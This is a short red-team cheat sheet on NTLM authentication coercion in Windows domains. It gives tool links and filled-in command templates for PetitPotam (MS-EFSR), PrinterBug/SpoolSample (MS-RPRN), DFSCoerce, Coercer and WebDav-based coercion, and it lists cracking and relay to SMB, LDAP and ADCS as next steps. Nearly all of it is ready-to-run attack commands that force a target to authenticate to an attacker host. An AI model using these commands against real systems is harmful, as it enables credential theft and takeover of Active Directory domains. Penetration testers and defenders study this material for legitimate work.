* Run responder/Inveigh/NTLMrelayx etc on another host, and then coerce authentication
** Crack NTLM hashes
** Relay NTLM hashes to SMB
** Relay NTLM hashes to LDAP
** Relay NTLM to Web (ADCS etc)

# MS-EFSR (PetitPotam)

https://github.com/topotam/PetitPotam

`python3 PetitPotam.py -d <domain> -u <username> -p <password> <attacker> <target>`

# MS-RPRN (PrinterBug)

https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py

`printerbug.py '<domain>'/'<user>':'<password>'@'<target>' '<attacker>'`

https://github.com/leechristensen/SpoolSample

`SpoolSample.exe <target> <attacker>`

# MS-DFSNM (DFSCoerce)

https://github.com/Wh04m1001/DFSCoerce

`dfscoerce.py -d <domain> -u <username> -p <password> <attacker> <target>`

# Coercer

* Script that will attempt multiple different coercion attacks

https://github.com/p0dalirius/Coercer 

# WebDav

* Check for WebClient enabled

`cme smb <target(s)> -d <domain> -u <username> -p <password> -M webdav`

* Force the victim to authenticate via WebDav

``python3 PetitPotam.py -d <domain> -u <username> -p <password> <attacker>@80/AAAA <target>`

* It seemed to work best using FQDN for attacker 